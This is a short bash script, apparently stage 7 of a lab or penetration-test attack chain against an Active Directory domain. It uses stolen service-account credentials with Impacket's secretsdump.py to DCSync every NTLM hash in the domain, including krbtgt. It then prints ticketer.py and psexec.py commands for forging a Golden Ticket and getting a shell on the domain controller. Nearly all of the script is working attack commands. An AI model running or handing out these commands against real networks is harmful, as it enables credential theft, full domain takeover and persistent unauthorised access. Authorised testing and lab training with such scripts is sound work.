#!/usr/bin/env bash
# ============================================================================
# Stage 7: DCSync - full domain compromise
# Using svc_backup (Domain Admin / replication rights holder) creds obtained
# in Stage 5.
# ============================================================================
set -euo pipefail

DC_IP="10.10.10.10"
DOMAIN="goadlite.local"
USER="svc_backup"
read -r -s -p "Enter svc_backup password: " PASS; echo

echo "[*] Running DCSync via Impacket secretsdump.py..."
secretsdump.py "${DOMAIN}/${USER}:${PASS}@${DC_IP}" -just-dc-ntlm

echo "[+] This dumps NTLM hashes for every account in the domain, including"
echo "    krbtgt - the key to forging Golden Tickets for persistence."
echo ""
echo "[*] (Optional, red-team persistence flavor) Forge a Golden Ticket with the krbtgt hash:"
echo "    ticketer.py -nthash <krbtgt_hash> -domain-sid <SID> -domain ${DOMAIN} Administrator"
echo "    export KRB5CCNAME=Administrator.ccache"
echo "    psexec.py -k -no-pass ${DOMAIN}/Administrator@dc01.${DOMAIN}"
echo ""
echo "[+] Domain Admin / full domain compromise achieved."
echo "    Document: timestamp, command output, and the full BloodHound path"
echo "    that led here for your pentest report."
